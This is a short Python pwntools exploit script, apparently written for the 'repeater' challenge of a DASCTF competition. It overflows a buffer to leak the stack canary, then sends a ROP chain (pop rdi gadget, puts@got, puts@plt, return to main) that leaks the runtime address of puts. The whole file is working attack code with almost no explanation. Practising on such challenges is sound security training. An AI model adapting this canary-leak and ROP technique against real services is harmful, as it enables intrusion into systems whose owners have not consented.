from pwn import *
context(log_level = 'debug')

q = remote("19b6c7113444bd65c55093d6.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="19b6c7113444bd65c55093d6.tcp-ctf2.dasctf.com")
elf = ELF(r"E:\ctf\CTF2\PWN\repeater\repeater")

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main_ = 0x4007D9

# main	.text	00000000004007D9	000000F1	00000038		R	.	.	.	.	.	B	T	.	.
payload = b'a' * (0x28) + b'b'
print(payload)

q.sendline(payload)
q.recvuntil(payload)
leak = q.recv(7)
print(len(leak), leak.hex())
carry = u64(b'\x00' + leak)
print(hex(carry))

# 0x00000000004005f9 : ret
# 0x0000000000400933 : pop rdi ; ret

payload = b'a' * (0x28) + p64(carry) + b'a' * 8 + p64(0x400933) + p64(puts_got) + p64(puts_plt) + p64(main_)
q.sendline(payload)

q.sendline(b'1')

q.recvuntil(b'hah,you are so stupid!!!')
puts_leak = u64(q.recv(6).ljust(8, b'\x00'))
print(hex(puts_leak))

q.recvall()